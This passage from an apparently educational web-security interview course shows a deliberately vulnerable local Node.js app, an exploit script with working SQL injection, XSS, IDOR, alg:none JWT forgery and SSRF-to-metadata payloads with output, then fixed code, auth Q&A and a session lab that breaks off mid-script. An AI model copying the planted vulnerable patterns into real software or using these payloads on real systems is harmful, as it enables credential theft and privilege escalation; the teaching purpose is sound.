  <span class="tok-comment">// BUG 1: SQL Injection via string concatenation</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/books') {
    const q = url.searchParams.get('q') || '';
    const sql = &#96;SELECT id, title FROM books WHERE title LIKE '%&#36;{q}%'&#96;;
    const rows = db.prepare(sql).all();
    return sendJson(res, 200, { rows });
  }

  <span class="tok-comment">// BUG 2: Reflected XSS via unescaped HTML interpolation</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/search') {
    const term = url.searchParams.get('term') || '';
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    return res.end(&#96;&lt;h1&gt;Results for: &#36;{term}&lt;/h1&gt;&#96;);
  }

  <span class="tok-comment">// Protected routes below</span>
  const user = verifyTokenVuln(req.headers.authorization);
  if (!user) return sendJson(res, 401, { error: 'UNAUTHENTICATED' });

  <span class="tok-comment">// BUG 3: IDOR / BOLA — authenticated, but missing owner_id check</span>
  if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/invoices/')) {
    const id = url.pathname.split('/').pop();
    const row = db.prepare('SELECT id, owner_id, total, note FROM invoices WHERE id = ?').get(id);
    if (!row) return sendJson(res, 404, { error: 'NOT_FOUND' });
    return sendJson(res, 200, { invoice: row });
  }

  <span class="tok-comment">// Admin-only route (exploited by BUG 4: alg:none forged token)</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/admin/stats') {
    if (user.role !== 'admin') return sendJson(res, 403, { error: 'FORBIDDEN' });
    return sendJson(res, 200, { secretRevenue: 98500000, actor: user.sub });
  }

  <span class="tok-comment">// BUG 5: SSRF — blindly fetches any client-supplied URL</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/preview') {
    const body = await readJson(req);
    const upstream = await fetch(body.url);
    const snippet = (await upstream.text()).slice(0, 120);
    return sendJson(res, 200, { fetchedFrom: body.url, snippet });
  }

  sendJson(res, 404, { error: 'NOT_FOUND' });
});

await new Promise((r) =&gt; mockMetadataServer.listen(META_PORT, '127.0.0.1', r));
await new Promise((r) =&gt; vulnApp.listen(APP_PORT, '127.0.0.1', r));

try {
  const base = &#96;http://127.0.0.1:&#36;{APP_PORT}&#96;;
  const anToken = signHs256({ sub: 'u-an', role: 'student' });

  <span class="tok-comment">// 1. SQL Injection</span>
  const sqliPayload = encodeURIComponent("' UNION SELECT email, password_hash FROM users --");
  const r1 = await fetch(&#96;&#36;{base}/api/books?q=&#36;{sqliPayload}&#96;).then((r) =&gt; r.json());
  console.log('[1] SQLi leaked rows:', JSON.stringify(r1.rows));

  <span class="tok-comment">// 2. Reflected XSS</span>
  const xssPayload = encodeURIComponent('&lt;img src=x onerror=alert(1)&gt;');
  const r2 = await fetch(&#96;&#36;{base}/search?term=&#36;{xssPayload}&#96;).then((r) =&gt; r.text());
  console.log('[2] Reflected XSS HTML:', r2);

  <span class="tok-comment">// 3. IDOR / BOLA (An reads Binh's private invoice)</span>
  const r3 = await fetch(&#96;&#36;{base}/api/invoices/inv-2&#96;, {
    headers: { Authorization: &#96;Bearer &#36;{anToken}&#96; },
  }).then((r) =&gt; r.json());
  console.log('[3] IDOR An read Binh invoice:', JSON.stringify(r3));

  <span class="tok-comment">// 4. JWT alg:none forgery to access /api/admin/stats</span>
  const forgedToken = &#96;&#36;{b64url({ alg: 'none', typ: 'JWT' })}.&#36;{b64url({ sub: 'u-an', role: 'admin' })}.&#96;;
  const r4 = await fetch(&#96;&#36;{base}/api/admin/stats&#96;, {
    headers: { Authorization: &#96;Bearer &#36;{forgedToken}&#96; },
  }).then((r) =&gt; r.json());
  console.log('[4] JWT alg:none admin bypass:', JSON.stringify(r4));

  <span class="tok-comment">// 5. SSRF to local mock cloud metadata service</span>
  const r5 = await fetch(&#96;&#36;{base}/api/preview&#96;, {
    method: 'POST',
    headers: { Authorization: &#96;Bearer &#36;{anToken}&#96;, 'Content-Type': 'application/json' },
    body: JSON.stringify({ url: &#96;http://127.0.0.1:&#36;{META_PORT}/latest/meta-data/iam/credentials&#96; }),
  }).then((r) =&gt; r.json());
  console.log('[5] SSRF metadata leak:', JSON.stringify(r5));
} finally {
  vulnApp.close();
  mockMetadataServer.close();
  db.close();
}</code></pre>

<p>Run <code>node chay/sec-10-4-phong-van/01-live-coding-audit-vuln.mjs</code> and read all 5 lines of output:</p>
<div class="out">[1] SQLi leaked rows: [{"id":1,"title":"Node.js Security Basics"},{"id":2,"title":"PostgreSQL Internals"},{"id":"admin@lab.local","title":"scrypt:demo-hash-admin"},{"id":"an@student.local","title":"scrypt:demo-hash-an"},{"id":"binh@student.local","title":"scrypt:demo-hash-binh"}]
[2] Reflected XSS HTML: &lt;h1&gt;Results for: &lt;img src=x onerror=alert(1)&gt;&lt;/h1&gt;
[3] IDOR An read Binh invoice: {"invoice":{"id":"inv-2","owner_id":"u-binh","total":1250000,"note":"Binh tuition fee (PRIVATE)"}}
[4] JWT alg:none admin bypass: {"secretRevenue":98500000,"actor":"u-an"}
[5] SSRF metadata leak: {"fetchedFrom":"http://127.0.0.1:18575/latest/meta-data/iam/credentials","snippet":"{&#92;"AccessKeyId&#92;":&#92;"ASIA-DEMO-TEMP-KEY&#92;",&#92;"SecretAccessKey&#92;":&#92;"DEMO-INTERNAL-SECRET&#92;"}"}</div>

<p>Every single attack succeeded in under a second: SQLi dumped the <code>users</code> table; XSS injected a live <code>&lt;img onerror=...&gt;</code> tag; An read Binh's tuition invoice despite valid authentication; an unsigned <code>alg:none</code> JWT unlocked <code>/api/admin/stats</code>; and SSRF read internal credentials from our loopback mock metadata service.</p>
<p>Now let us write the <strong>interview-grade fixed version</strong> in Demo 2. Two Node.js details worth saying aloud in an interview: (1) <code>crypto.timingSafeEqual(expected, provided)</code> compares two byte buffers of equal length in constant time so an attacker cannot guess an HMAC signature byte-by-byte from response timing (again, use a vetted JWT library with pinned <code>algorithms</code> in production); (2) <code>net.isIP(host) !== 0</code> from Node's built-in <code>node:net</code> detects raw IPv4/IPv6 literals (like <code>127.0.0.1</code> or <code>169.254.169.254</code>) immediately, yet a hostname allow-list alone is <em>not</em> enough for production SSRF defense. Even a domain name can resolve to an internal IP or switch from a public IP during validation to <code>127.0.0.1</code> / <code>169.254.169.254</code> during the actual fetch (<strong>DNS rebinding</strong>), or answer with an HTTP <code>302</code> redirect pointing at an internal host — so production SSRF guards must resolve DNS and check the destination IP, pin or connect to that validated IP, and disable following redirects (<code>redirect: 'manual'</code>). <em>Note: Demo 2 only illustrates the protocol + host allow-list + raw-IP layer; it does not yet defend against DNS rebinding or redirects.</em></p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-4-phong-van/02-live-coding-audit-fixed.mjs</span>
<span class="tok-comment">// Local-only interview demo (127.0.0.1:18572 + mock metadata 127.0.0.1:18576).</span>
<span class="tok-comment">// Fixes all 5 live-coding vulnerabilities and re-runs the exact same 5 exploits.</span>
import http from 'node:http';
import crypto from 'node:crypto';
import net from 'node:net';
import { DatabaseSync } from 'node:sqlite';

const APP_PORT = 18572;
const META_PORT = 18576;
const JWT_SECRET = 'demo-interview-secret-do-not-hardcode';
const ALLOWED_PREVIEW_HOSTS = new Set(['docs.example.org']);

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id TEXT PRIMARY KEY, email TEXT, password_hash TEXT, role TEXT);
  CREATE TABLE books (id INTEGER PRIMARY KEY, title TEXT);
  CREATE TABLE invoices (id TEXT PRIMARY KEY, owner_id TEXT, total INTEGER, note TEXT);

  INSERT INTO users VALUES
    ('u-an', 'an@student.local', 'scrypt:demo-hash-an', 'student'),
    ('u-binh', 'binh@student.local', 'scrypt:demo-hash-binh', 'student'),
    ('u-admin', 'admin@lab.local', 'scrypt:demo-hash-admin', 'admin');
  INSERT INTO books VALUES (1, 'Node.js Security Basics'), (2, 'PostgreSQL Internals');
  INSERT INTO invoices VALUES
    ('inv-1', 'u-an', 200000, 'An lab fee'),
    ('inv-2', 'u-binh', 1250000, 'Binh tuition fee (PRIVATE)');
&#96;);

function b64url(obj) {
  return Buffer.from(JSON.stringify(obj)).toString('base64url');
}

function signHs256(payload) {
  const header = b64url({ alg: 'HS256', typ: 'JWT' });
  const body = b64url(payload);
  const sig = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{header}.&#36;{body}&#96;).digest('base64url');
  return &#96;&#36;{header}.&#36;{body}.&#36;{sig}&#96;;
}

<span class="tok-comment">// FIX 4: Strict algorithm allow-list (HS256 only) + constant-time signature comparison</span>
function verifyTokenFixed(authHeader) {
  const token = (authHeader || '').replace(/^Bearer /, '');
  const parts = token.split('.');
  if (parts.length !== 3 || !parts[2]) return null;
  try {
    const header = JSON.parse(Buffer.from(parts[0], 'base64url').toString('utf8'));
    if (header.alg !== 'HS256') return null; <span class="tok-comment">// Reject alg:none or algorithm confusion</span>
    const expected = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest();
    const provided = Buffer.from(parts[2], 'base64url');
    if (expected.length !== provided.length) return null;
    if (!crypto.timingSafeEqual(expected, provided)) return null;
    return JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
  } catch {
    return null;
  }
}

<span class="tok-comment">// FIX 2: Context-aware HTML entity escaping</span>
function escapeHtml(str) {
  return String(str)
    .replaceAll('&amp;', '&amp;amp;')
    .replaceAll('&lt;', '&amp;lt;')
    .replaceAll('&gt;', '&amp;gt;')
    .replaceAll('"', '&amp;quot;')
    .replaceAll("'", '&amp;#39;');
}

<span class="tok-comment">// FIX 5: Strict SSRF URL guard (https only, allow-listed public hosts, no raw IPs/localhost)</span>
function validatePreviewUrl(rawUrl) {
  let parsed;
  try {
    parsed = new URL(String(rawUrl || ''));
  } catch {
    return { ok: false, reason: 'INVALID_URL' };
  }
  if (parsed.protocol !== 'https:') return { ok: false, reason: 'HTTPS_REQUIRED' };
  const host = parsed.hostname.toLowerCase();
  if (host === 'localhost' || host.endsWith('.local') || net.isIP(host) !== 0) {
    return { ok: false, reason: 'INTERNAL_OR_IP_BLOCKED' };
  }
  if (!ALLOWED_PREVIEW_HOSTS.has(host)) return { ok: false, reason: 'HOST_NOT_ALLOWLISTED' };
  return { ok: true, parsed };
}

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; {
      try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); }
    });
  });
}

function sendJson(res, status, data) {
  res.writeHead(status, { 'Content-Type': 'application/json', 'X-Content-Type-Options': 'nosniff' });
  res.end(JSON.stringify(data));
}

const mockMetadataServer = http.createServer((req, res) =&gt; {
  sendJson(res, 200, { AccessKeyId: 'ASIA-DEMO-TEMP-KEY', SecretAccessKey: 'DEMO-INTERNAL-SECRET' });
});

const fixedApp = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{APP_PORT}&#96;);

  <span class="tok-comment">// FIX 1: Parameterized SQL query (binds user input strictly as data)</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/books') {
    const q = url.searchParams.get('q') || '';
    const rows = db.prepare('SELECT id, title FROM books WHERE title LIKE ?').all(&#96;%&#36;{q}%&#96;);
    return sendJson(res, 200, { rows });
  }

  <span class="tok-comment">// FIX 2: Escaped HTML + strict Content-Security-Policy header</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/search') {
    const term = url.searchParams.get('term') || '';
    res.writeHead(200, {
      'Content-Type': 'text/html; charset=utf-8',
      'Content-Security-Policy': "default-src 'self'",
      'X-Content-Type-Options': 'nosniff',
    });
    return res.end(&#96;&lt;h1&gt;Results for: &#36;{escapeHtml(term)}&lt;/h1&gt;&#96;);
  }

  const user = verifyTokenFixed(req.headers.authorization);
  if (!user) return sendJson(res, 401, { error: 'UNAUTHENTICATED' });

  <span class="tok-comment">// FIX 3: Enforce per-record ownership directly in the query (blocks IDOR/BOLA)</span>
  if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/invoices/')) {
    const id = url.pathname.split('/').pop();
    const row = db
      .prepare('SELECT id, owner_id, total, note FROM invoices WHERE id = ? AND owner_id = ?')
      .get(id, user.sub);
    if (!row) return sendJson(res, 404, { error: 'INVOICE_NOT_FOUND' });
    return sendJson(res, 200, { invoice: row });
  }

  <span class="tok-comment">// FIX 4 protects this admin route because forged alg:none returns 401 above</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/admin/stats') {
    if (user.role !== 'admin') return sendJson(res, 403, { error: 'FORBIDDEN' });
    return sendJson(res, 200, { secretRevenue: 98500000, actor: user.sub });
  }

  <span class="tok-comment">// FIX 5: Validate URL against strict allow-list before any outbound fetch</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/preview') {
    const body = await readJson(req);
    const check = validatePreviewUrl(body.url);
    if (!check.ok) return sendJson(res, 400, { error: check.reason });
    return sendJson(res, 200, { ok: true, host: check.parsed.hostname });
  }

  sendJson(res, 404, { error: 'NOT_FOUND' });
});

await new Promise((r) =&gt; mockMetadataServer.listen(META_PORT, '127.0.0.1', r));
await new Promise((r) =&gt; fixedApp.listen(APP_PORT, '127.0.0.1', r));

try {
  const base = &#96;http://127.0.0.1:&#36;{APP_PORT}&#96;;
  const anToken = signHs256({ sub: 'u-an', role: 'student' });

  const sqliPayload = encodeURIComponent("' UNION SELECT email, password_hash FROM users --");
  const r1 = await fetch(&#96;&#36;{base}/api/books?q=&#36;{sqliPayload}&#96;).then((r) =&gt; r.json());
  console.log('[1] SQLi blocked (0 leaked rows):', JSON.stringify(r1));

  const xssPayload = encodeURIComponent('&lt;img src=x onerror=alert(1)&gt;');
  const r2Res = await fetch(&#96;&#36;{base}/search?term=&#36;{xssPayload}&#96;);
  console.log('[2] XSS escaped HTML:', await r2Res.text(), '| CSP:', r2Res.headers.get('content-security-policy'));

  const r3Res = await fetch(&#96;&#36;{base}/api/invoices/inv-2&#96;, {
    headers: { Authorization: &#96;Bearer &#36;{anToken}&#96; },
  });
  console.log('[3] IDOR blocked:', r3Res.status, await r3Res.text());

  const forgedToken = &#96;&#36;{b64url({ alg: 'none', typ: 'JWT' })}.&#36;{b64url({ sub: 'u-an', role: 'admin' })}.&#96;;
  const r4Res = await fetch(&#96;&#36;{base}/api/admin/stats&#96;, {
    headers: { Authorization: &#96;Bearer &#36;{forgedToken}&#96; },
  });
  console.log('[4] JWT alg:none blocked:', r4Res.status, await r4Res.text());

  const r5Res = await fetch(&#96;&#36;{base}/api/preview&#96;, {
    method: 'POST',
    headers: { Authorization: &#96;Bearer &#36;{anToken}&#96;, 'Content-Type': 'application/json' },
    body: JSON.stringify({ url: &#96;http://127.0.0.1:&#36;{META_PORT}/latest/meta-data/iam/credentials&#96; }),
  });
  console.log('[5] SSRF blocked:', r5Res.status, await r5Res.text());
} finally {
  fixedApp.close();
  mockMetadataServer.close();
  db.close();
}</code></pre>

<p>Run <code>node chay/sec-10-4-phong-van/02-live-coding-audit-fixed.mjs</code>:</p>
<div class="out">[1] SQLi blocked (0 leaked rows): {"rows":[]}
[2] XSS escaped HTML: &lt;h1&gt;Results for: &amp;lt;img src=x onerror=alert(1)&amp;gt;&lt;/h1&gt; | CSP: default-src 'self'
[3] IDOR blocked: 404 {"error":"INVOICE_NOT_FOUND"}
[4] JWT alg:none blocked: 401 {"error":"UNAUTHENTICATED"}
[5] SSRF blocked: 400 {"error":"HTTPS_REQUIRED"}</div>

<p>Look at line <code>[3]</code>: returning <code>404 INVOICE_NOT_FOUND</code> (instead of <code>403 FORBIDDEN</code>) is also a great interview detail to mention when asked about IDOR — it prevents an attacker from even probing whether <code>inv-2</code> exists!</p>

<h3>5. Question Bank B &amp; Hands-on Lab (Part 3): Passwords, sessions, JWT revocation &amp; OAuth traps</h3>
<p>Authentication and session design generate the sharpest follow-up questions in Node.js and Next.js interviews (<a href="/courses/authentication">Authentication course</a>). Before jumping into the Q&amp;A and Demo 3, trace two core mechanisms step by step so terms like <code>roleVersion</code> (<code>rv</code>) and <strong>pre-account hijacking</strong> click immediately:</p>

<p><strong>How <code>roleVersion</code> (<code>rv</code>) revokes a stolen JWT in 4 steps:</strong></p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1 · Login</span><span class="lz-t">Issue token with <code>rv = 1</code></span><span class="lz-d">DB stores <code>role_version = 1</code> for An. Login signs a JWT containing <code>{ sub: "u-an", rv: 1 }</code> (plus a hashed refresh token stored server-side).</span></div>
<div class="lz-step"><span class="lz-k">Step 2 · Password change</span><span class="lz-t">Bump DB <code>role_version</code> 1 &rarr; 2</span><span class="lz-d">An changes password. The server updates <code>password_hash</code>, increments <code>role_version</code> in DB from <code>1</code> to <code>2</code>, and returns a fresh JWT with <code>rv: 2</code>.</span></div>
<div class="lz-step"><span class="lz-k">Step 3 · Old token used</span><span class="lz-t">Compare JWT <code>rv = 1</code> vs. DB <code>rv = 2</code></span><span class="lz-d">An attacker replays the stolen token (<code>rv: 1</code>). Auth middleware verifies the signature, then reads DB <code>role_version = 2</code> and detects a mismatch.</span></div>
<div class="lz-step"><span class="lz-k">Step 4 · Instant block</span><span class="lz-t">Reject with <code>401 SESSION_REVOKED</code></span><span class="lz-d">Every old access and refresh token dies immediately — even before <code>exp</code> expires — while An's new token (<code>rv: 2</code>) keeps working.</span></div>
</div>

<p><strong>How OAuth pre-account hijacking happens in 3 steps (and why clearing the old password fixes it):</strong></p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1 · Attacker pre-registers</span><span class="lz-t">Unverified local account created</span><span class="lz-d">Before the victim ever signs up, the attacker registers <code>victim@fpt.edu.vn</code> with <code>AttackerPass!99</code>. The account stays <code>email_verified = 0</code>.</span></div>
<div class="lz-step"><span class="lz-k">Step 2 · Victim clicks Google</span><span class="lz-t">Buggy merge flips verified flag only</span><span class="lz-d">The victim clicks "Sign in with Google" (<code>email_verified: true</code>). A buggy backend merges by email and sets <code>email_verified = 1</code> without wiping the pre-set password.</span></div>
<div class="lz-step"><span class="lz-k">Step 3 · Both sides get in</span><span class="lz-t">Attacker still logs in &rarr; Fix wipes password</span><span class="lz-d">Victim enters via Google while the attacker logs into the same account with <code>AttackerPass!99</code>. <strong>Fix:</strong> set <code>password_hash = NULL</code> and bump <code>role_version</code> on unverified OAuth merge.</span></div>
</div>

<p>Now prepare these four high-yield answers:</p>
<ol>
<li><strong>"Explain Encoding vs. Encryption vs. Hashing — and how should you store user passwords?"</strong><br>
<em>R-E-F-T:</em> <strong>Encoding</strong> (Base64, URL encoding) is reversible by anyone without a secret — strictly for transport formatting, zero confidentiality. <strong>Encryption</strong> (AES-GCM) is reversible <em>with a key</em> — used for data you must read back later (like stored OAuth tokens). <strong>Hashing</strong> is one-way. For passwords, never use fast hashes like MD5 or SHA-256 (GPUs brute-force billions per second); use a <strong>slow password hashing function with a tunable cost factor</strong>: prefer <code>Argon2id</code> or <code>scrypt</code> because they are also <strong>memory-hard</strong> (resisting GPU/ASIC attacks), while <code>bcrypt</code> (with cost &ge; 12) is an acceptable and widely used choice even though it is slow/cost-tunable rather than memory-hard. Always pair with a <strong>unique random salt per user</strong> (so identical passwords hash differently, defeating rainbow tables) and verify with constant-time comparison (<a href="/courses/web-security/learn?lessonSlug=sec-4-1-mat-khau">Lesson 4.1</a>, <a href="/courses/applied-cryptography">Applied Cryptography course</a>).</li>
<li><strong>"Session cookies vs. JWT — and where should a web app store tokens in the browser?"</strong><br>
<em>R-E-F-T:</em> Server-side sessions store only a random opaque ID in a cookie; every request looks up Redis/DB, making instant logout trivial. Stateless JWTs embed signed claims (remember: JWT payload is Base64URL-encoded, <em>not</em> encrypted — never put secrets inside!). In a browser, storing a JWT in <code>localStorage</code> lets any XSS script steal it in one line (<code>localStorage.getItem('token')</code>). Prefer an <code>HttpOnly; Secure; SameSite=Lax</code> cookie (unreadable by JavaScript) paired with CSRF protection (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a>, <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Lesson 4.3</a>).</li>
<li><strong>"If a user changes their password or an attacker steals a JWT, how do you revoke it before <code>exp</code>?"</strong><br>
<em>R-E-F-T:</em> Combine three controls: (1) keep access tokens short-lived (e.g., 5–15 minutes); (2) store refresh tokens server-side (hashed in DB/Redis) with <strong>refresh token rotation</strong> (each renewal issues a brand-new refresh token and invalidates the previous one so reuse signals theft and stops renewal); (3) embed a <code>roleVersion</code> / <code>tokenVersion</code> (<code>rv</code>) claim in the JWT and compare it against DB/Redis on protected routes and <code>/auth/refresh</code> — bumping <code>roleVersion</code> on password change, role change, or "Log out all devices" kills every old token immediately as shown in the 4-step flow above.</li>
<li><strong>"What security pitfalls happen when integrating Google/OAuth 2.0 login?"</strong><br>
<em>R-E-F-T:</em> Always enforce <code>state</code> (a random per-login token bound to the browser session to block login CSRF) and <strong>PKCE</strong> (Proof Key for Code Exchange — a cryptographic <code>code_verifier</code>/<code>code_challenge</code> pair proving the client exchanging the auth code is the same one that started login, stopping code interception), verify the identity provider explicitly returns <code>email_verified: true</code> (proving the user actually controls that inbox), and prevent <strong>pre-account hijacking</strong> when auto-merging accounts by email: if an existing local account is <em>unverified</em>, wipe its pre-set password (<code>password_hash = NULL</code>) and bump <code>role_version</code>.</li>
</ol>

<p>Demo 3 proves all four answers live on <code>127.0.0.1:18573</code>: salted <code>scrypt</code> hashing, hardened <code>Set-Cookie</code> flags, immediate JWT revocation via <code>roleVersion</code> on password change, and OAuth unverified-account password wipe:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-4-phong-van/03-auth-session-interview-lab.mjs</span>
<span class="tok-comment">// Local-only demo (127.0.0.1:18573) proving the 4 most asked Auth/Session interview follow-ups:</span>
<span class="tok-comment">// (A) scrypt + random salt + timingSafeEqual, (B) HttpOnly/Secure/SameSite cookie flags,</span>
<span class="tok-comment">// (C) JWT revocation via roleVersion on password change, (D) OAuth unverified account merge fix.</span>
import http from 'node:http';
import crypto from 'node:crypto';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18573;
const JWT_SECRET = 'demo-auth-session-secret';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (
    id TEXT PRIMARY KEY,
    email TEXT UNIQUE NOT NULL,
    password_hash TEXT,
    email_verified INTEGER NOT NULL DEFAULT 0,
    role_version INTEGER NOT NULL DEFAULT 1
  );
&#96;);

function hashPassword(plain) {
  const salt = crypto.randomBytes(16).toString('hex');
  const derived = crypto.scryptSync(plain, salt, 32).toString('hex');
  return &#96;scrypt:&#36;{salt}:&#36;{derived}&#96;;
}

function verifyPassword(plain, stored) {
  if (!stored || !stored.startsWith('scrypt:')) return false;
  const [, salt, hexHash] = stored.split(':');
  const expected = Buffer.from(hexHash, 'hex');
  const actual = crypto.scryptSync(plain, salt, 32);
  return expected.length === actual.length &amp;&amp; crypto.timingSafeEqual(expected, actual);
}

function signToken(payload) {
  const h = Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url');
  const b = Buffer.from(JSON.stringify(payload)).toString('base64url');
  const s = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{h}.&#36;{b}&#96;).digest('base64url');
  return &#96;&#36;{h}.&#36;{b}.&#36;{s}&#96;;
}

function verifyTokenWithVersion(authHeader) {
  const token = (authHeader || '').replace(/^Bearer /, '');
  const parts = token.split('.');
  if (parts.length !== 3 || !parts[2]) return { ok: false, code: 'INVALID_TOKEN' };
  const expected = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest();
  const provided = Buffer.from(parts[2], 'base64url');
  if (expected.length !== provided.length || !crypto.timingSafeEqual(expected, provided)) {
    return { ok: false, code: 'BAD_SIGNATURE' };
  }
  const payload = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
  const user = db.prepare('SELECT id, email, role_version FROM users WHERE id = ?').get(payload.sub);
  if (!user) return { ok: false, code: 'USER_NOT_FOUND' };
  if (payload.rv !== user.role_version) return { ok: false, code: 'SESSION_REVOKED' };
  return { ok: true, user };
}

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; {
      try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); }
    });
  });
}

function sendJson(res, status, data, extraHeaders = {}) {
  res.writeHead(status, { 'Content-Type': 'application/json', ...extraHeaders });
  res.end(JSON.stringify(data));
}

<span class="tok-comment">// Seed user An (verified)</span>
db.prepare('INSERT INTO users (id, email, password_hash, email_verified, role_version) VALUES (?, ?, ?, 1, 1)')
  .run('u-an', 'an@fpt.edu.vn', hashPassword('OldPass!2026#'));

const server = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{PORT}&#96;);

  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/register') {
    const { id, email, password } = await readJson(req);
    db.prepare('INSERT INTO users (id, email, password_hash, email_verified, role_version) VALUES (?, ?, ?, 0, 1)')
      .run(id, email, hashPassword(password));
    return sendJson(res, 201, { id, email, emailVerified: false });
  }

  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/login') {
    const { email, password } = await readJson(req);
    const user = db.prepare('SELECT * FROM users WHERE email = ?').get(email);
    if (!user) return sendJson(res, 401, { error: 'INVALID_CREDENTIALS' });
    if (!user.email_verified) return sendJson(res, 403, { error: 'EMAIL_NOT_VERIFIED' });
    if (!user.password_hash) return sendJson(res, 401, { error: 'PASSWORD_LOGIN_DISABLED' });
    if (!verifyPassword(password, user.password_hash)) return sendJson(res, 401, { error: 'INVALID_CREDENTIALS' });

    const token = signToken({ sub: user.id, rv: user.role_version });
    const sid = crypto.randomBytes(16).toString('hex');
    return sendJson(
      res,
      200,
      { token, roleVersion: user.role_version },
      { 'Set-Cookie': &#96;sid=&#36;{sid}; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600&#96; }
    );
  }

  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/me') {
    const check = verifyTokenWithVersion(req.headers.authorization);
    if (!check.ok) return sendJson(res, 401, { error: check.code });
    return sendJson(res, 200, { id: check.user.id, email: check.user.email, roleVersion: check.user.role_version });
  }

  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/change-password') {
    const check = verifyTokenWithVersion(req.headers.authorization);
    if (!check.ok) return sendJson(res, 401, { error: check.code });
    const { newPassword } = await readJson(req);
    db.prepare('UPDATE users SET password_hash = ?, role_version = role_version + 1 WHERE id = ?')
      .run(hashPassword(newPassword), check.user.id);
    const updated = db.prepare('SELECT role_version FROM users WHERE id = ?').get(check.user.id);
    const freshToken = signToken({ sub: check.user.id, rv: updated.role_version });
    return sendJson(res, 200, { message: 'PASSWORD_UPDATED', newRoleVersion: updated.role_version, freshToken });
  }

  <span class="tok-comment">// OAuth login: when merging into an UNVERIFIED email account, wipe any pre-registered password!</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/oauth/google') {
    const { email } = await readJson(req);
    const existing = db.prepare('SELECT * FROM users WHERE email = ?').get(email);
    if (existing &amp;&amp; existing.email_verified === 0) {
      db.prepare('UPDATE users SET email_verified = 1, password_hash = NULL, role_version = role_version + 1 WHERE id = ?')
        .run(existing.id);
      return sendJson(res, 200, { merged: true, clearedUnverifiedPassword: true });
    }
    return sendJson(res, 200, { merged: false });
  }

  sendJson(res, 404, { error: 'NOT_FOUND' });
});

await new Promise((r) =&gt; server.listen(PORT, '127.0.0.1', r));

try {
  const base = &#96;http://127.0.0.1:&#36;{PORT}&#96;;

  <span class="tok-comment">// Scenario A: Same password hashed twice produces completely different salted hashes</span>
  const h1 = hashPassword('DemoPass!2026');
  const h2 = hashPassword('DemoPass!2026');
  console.log('[A] Salted scrypt hashes differ:', h1 !== h2, '| verify h1:', verifyPassword('DemoPass!2026', h1));

  <span class="tok-comment">// Scenario B + C: Login -&gt; inspect hardened cookie -&gt; change password -&gt; old JWT immediately revoked</span>
  const loginRes = await fetch(&#96;&#36;{base}/auth/login&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email: 'an@fpt.edu.vn', password: 'OldPass!2026#' }),
  });
  const cookieHeader = loginRes.headers.get('set-cookie');
  const { token: oldToken } = await loginRes.json();
  const cookieFlags = cookieHeader.replace(/sid=[^;]+/, 'sid=&lt;redacted&gt;');
  console.log('[B] Hardened Set-Cookie:', cookieFlags);

  const beforeChange = await fetch(&#96;&#36;{base}/api/me&#96;, { headers: { Authorization: &#96;Bearer &#36;{oldToken}&#96; } });
  console.log('[C1] Before password change /api/me:', beforeChange.status, await beforeChange.text());

  const changeRes = await fetch(&#96;&#36;{base}/auth/change-password&#96;, {
    method: 'POST',
    headers: { Authorization: &#96;Bearer &#36;{oldToken}&#96;, 'Content-Type': 'application/json' },
    body: JSON.stringify({ newPassword: 'NewStrongPass!2026#' }),
  }).then((r) =&gt; r.json());
  console.log('[C2] Password changed, newRoleVersion:', changeRes.newRoleVersion);

  const afterOld = await fetch(&#96;&#36;{base}/api/me&#96;, { headers: { Authorization: &#96;Bearer &#36;{oldToken}&#96; } });
  console.log('[C3] Old JWT after password change:', afterOld.status, await afterOld.text());

  const afterNew = await fetch(&#96;&#36;{base}/api/me&#96;, { headers: { Authorization: &#96;Bearer &#36;{changeRes.freshToken}&#96; } });
  console.log('[C4] Fresh JWT after password change:', afterNew.status, await afterNew.text());

  <span class="tok-comment">// Scenario D: OAuth pre-account hijacking defense</span>
  await fetch(&#96;&#36;{base}/auth/register&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
